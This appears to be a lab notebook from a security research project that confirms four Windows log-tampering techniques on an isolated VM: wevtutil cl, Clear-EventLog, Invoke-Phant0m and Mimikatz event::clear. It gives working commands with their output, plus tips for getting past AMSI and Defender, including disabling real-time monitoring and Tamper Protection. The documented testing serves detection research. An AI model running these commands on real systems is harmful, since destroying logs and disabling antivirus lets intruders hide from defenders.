# Techniques (P0-5)

**Status: DONE (8 Dec 2026).** All 4 planned techniques confirmed working on
the lab VM. Mimikatz policy/version decision lives in `docs/DECISIONS.md`
D-007 (from a separate literature-review pass); this file supplies the actual
lab confirmation D-007 was waiting on, plus the other 3 techniques.

Tested on `EVTX-LAB`, restored to `clean-baseline-with-shared-folder` first
(see `docs/SNAPSHOT_WORKFLOW.md`), restored again afterward.

## 1. `wevtutil cl` (built-in)

```powershell
wevtutil cl Application
Get-WinEvent -LogName Application -MaxEvents 1
```
**Confirmed working**: ran with no error; the follow-up `Get-WinEvent` failed
with "No events were found that match the specified selection criteria" --
genuinely empty, not just "command didn't error."

## 2. PowerShell `Clear-EventLog` (built-in)

```powershell
Clear-EventLog -LogName Application
```
**Confirmed working**: ran with no error. (Log was already empty from Test 1,
so this mainly confirmed the command itself executes cleanly on this system --
worth re-testing on a log with content present, if a future run needs that
specific confirmation.) Note: `Clear-EventLog` only works on classic logs
(Application/System/Security), not newer channel-based logs -- that's expected
behaviour, not a bug, if it's ever tried against e.g.
`Microsoft-Windows-TaskScheduler/Operational`.

## 3. Invoke-Phant0m

**Source**: the genuine script by Halil Dalabasmaz (hlldz), sourced from the
actively-maintained BC-SECURITY/Empire project --
`empire/server/data/module_source/management/Invoke-Phant0m.ps1`, BSD-style
licence. Confirmed by cloning the repo directly and checking the file's own
`.NOTES` header, which credits the original author -- not a random/unverified
copy from search results.

**Confirmed working, and genuinely verified** (not just trusting the script's
own success message):
```powershell
Import-Module Z:\data\techniques\Invoke-Phant0m.ps1
Invoke-Phant0m
```
Output: killed 4 Event Log service threads (PIDs 1244, 1680, 1684, 1708),
reported success.

**Verification** (this is the part that matters -- a script claiming success
is not evidence on its own, see E-003/D-006 for exactly this lesson from the
ledger generator):
```powershell
Get-Service EventLog              # showed: Running (the whole time)
cmd.exe /c echo test-after-phantom
Get-Date                          # to have an exact timestamp to compare against
Get-WinEvent -LogName Security -MaxEvents 3
```
First attempt was ambiguous (newest event was ~84 seconds before the check, could
have been the echo or something else). Repeated with an unambiguous second
marker:
```powershell
cmd.exe /c echo PHANTOM-TEST-MARKER-2
Get-Date
Get-WinEvent -LogName Security -MaxEvents 3
```
**Result**: `Get-Date` showed 9:33:22 AM; the newest Security log event was
still from 9:31:30 AM (an unrelated background WMI process-creation event) --
neither marker command produced any new 4688 event at all. Service shows
"Running" but is a genuine zombie: alive in process list, dead for logging
purposes. This is the technique working exactly as designed, confirmed by
direct test rather than assumed from its own output.

## 4. Mimikatz `event::clear`

**Source and policy**: see `docs/DECISIONS.md` D-007 (confirmed in scope under
institution policy) and `docs/SOURCES.md` S-057. Official gentilkiwi release
2.2.0 (20220919).

**Confirmed working**:
```powershell
cd C:\Temp\mimikatz\Win32   # see "Operational notes" below for why Win32, and why C:\Temp
.\mimikatz.exe
```
```
privilege::debug
event::clear
exit
```
Output:
```
mimikatz # event::clear
Using "Security" event log :
- 1798 event(s)
- Cleared !
- 1 event(s)
```
Cleared 1798 events, left 1 (the clear-event itself -- Windows always logs that
the log was cleared, which is itself a detection opportunity worth remembering
for later phases). Hashes: see `docs/TOOLS.md` Mimikatz row and D-007.

## Operational notes (genuine findings from this session, not just a test log)

These cost real time to work through and are worth keeping so they don't get
rediscovered the hard way on a future VM setup:

1. **Pasting multiple PowerShell lines as one block risks AMSI blocking the
   whole block over a single flagged line.** `Invoke-Phant0m` got blocked with
   "This script contains malicious content" the first few attempts, even
   though the actual problem was a *different* line in the same pasted block
   (`Set-MpPreference`) never having taken effect, which left Defender active
   to catch the Phant0m import on the next line. Run commands individually
   when testing anything AV-sensitive.
2. **`Set-MpPreference -DisableRealtimeMonitoring $true` can silently no-op if
   Tamper Protection is enabled** -- the command returns with no error either
   way, so it looks like it worked. Always verify with
   `Get-MpComputerStatus | Select RealTimeProtectionEnabled, IsTamperProtected`
   rather than trusting the exit code. Tamper Protection has to be turned off
   via the Windows Security GUI; there's no supported PowerShell toggle for it.
3. **A VirtualBox shared folder is NOT an antivirus isolation boundary.** Files
   accessed through it (e.g. `Z:\...`) are physically sitting in the host's own
   WSL filesystem, and the HOST's Defender scans and can quarantine them --
   independently of whatever Defender settings are configured *inside* the VM.
   This caused repeated silent file disappearance (`mimikatz.exe` x64 vanished
   between a successful `Get-ChildItem` and the next access) until host-side
   Defender was addressed too, not just the VM's. For any future transfer of
   AV-sensitive tools onto the lab VM: expect to handle exclusions/pausing on
   BOTH the host and the VM, not just one.
4. Mimikatz's x64 build didn't survive this process (quarantined before the
   host-side fix was in place); the Win32 build did. `event::clear` is not
   expected to behave differently between builds, but this means the project
   has only directly confirmed the Win32 build -- worth a note if a later
   claim specifically needs the x64 binary.

## Summary table

| Technique | Source | Runs on lab VM? | Notes |
| --- | --- | --- | --- |
| `wevtutil cl` | built-in | Confirmed | Clean |
| `Clear-EventLog` | built-in | Confirmed | Classic logs only (expected limitation) |
| Invoke-Phant0m | BC-SECURITY/Empire (hlldz original) | Confirmed, verified | Genuinely stops logging, confirmed via marker test |
| Mimikatz `event::clear` | gentilkiwi official 2.2.0 (20220919) | Confirmed | 1798 events cleared, Win32 build |
